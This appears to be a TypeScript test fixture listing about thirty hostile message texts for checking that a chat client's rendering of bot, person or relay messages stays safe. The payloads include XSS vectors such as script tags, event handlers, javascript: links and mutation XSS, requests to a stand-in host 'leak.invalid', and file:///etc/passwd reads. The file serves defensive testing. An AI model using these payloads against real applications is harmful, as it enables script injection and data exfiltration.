// Text a bot, a person or the relay could send, one string per attack (the prototype's 34 rows of
// 2026-12-06, in the design's measured section 2). Each tries to become an element, run a script or
// leave the machine: `LEAK` is a name nobody resolves, `LOOP` a port the test listens on.
export const LEAK = "http://leak.invalid";

export const hostileTexts = (loop: string): string[] => [
  '<script>__pwn("script")</script>',
  "<img src=x onerror=\"__pwn('img-onerror')\">",
  "<svg onload=\"__pwn('svg-onload')\"></svg>",
  "<iframe srcdoc=\"<script>parent.__pwn('iframe-srcdoc')</script>\"></iframe>",
  "<iframe src=\"javascript:parent.__pwn('iframe-js')\"></iframe>",
  '[click me](javascript:__pwn("md-link-js"))',
  '[data link](data:text/html,<script>__pwn("data-link")</script>)',
  "<a href=\"javascript:__pwn('a-js')\">link</a>",
  "<details open ontoggle=\"__pwn('ontoggle')\">x</details>",
  "<input autofocus onfocus=\"__pwn('onfocus')\">",
  `<style>@import "${LEAK}/x.css"; body{background:url(${loop}/leak.png)}</style>`,
  `<link rel=stylesheet href="${LEAK}/x.css">`,
  `<meta http-equiv="refresh" content="0;url=${LEAK}/refresh">`,
  `<base href="${LEAK}/">`,
  `<form action="${LEAK}/form"><button class=submit-me>go</button></form>`,
  `<object data="${LEAK}/x.swf"></object><embed src="${LEAK}/embed">`,
  `<img src="${loop}/track.png">`,
  '```html\n<script>__pwn("in-code-fence")</script>\n```',
  '| a | b |\n|---|---|\n| <img src=x onerror=__pwn("table-cell")> | `<script>__pwn("cell-code")</script>` |',
  '# <img src=x onerror=__pwn("heading")>',
  '- <svg/onload=__pwn("list")>',
  '> <body onload=__pwn("quote")>',
  '**<b onmouseover=__pwn("bold")>x</b>**',
  `[<img src=x onerror=__pwn("link-text")>](${LEAK}/ok)`,
  `<a href="${LEAK}/blank" target="_blank">open a window</a>`,
  "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=__pwn('mxss')&gt;\">",
  '<template shadowrootmode="open"><script>__pwn("declarative-shadow")</script></template>',
  `<webview src="${LEAK}/webview" nodeintegration></webview>`,
  '<img src="file:///etc/passwd"><img src="app://main/../../main.mjs">',
  `${String.fromCharCode(0x202e)}right-to-left override, then <script>__pwn('rtl')</script>`,
  // biome-ignore lint/suspicious/noTemplateCurlyInString: the text is hostile on purpose
  '{{constructor.constructor("__pwn(\'template\')")()}} ${__pwn("interpolation")}',
  `<script src="${LEAK}/x.js"></script><script src="/hostile.js"></script>`,
  `long ${"<img src=x onerror=__pwn('long')>".repeat(4000)}`,
];

/** The same attack in every other field a bot or a person controls. */
export const EVIL_FIELD = "<img src=x onerror=__pwn('field')>";
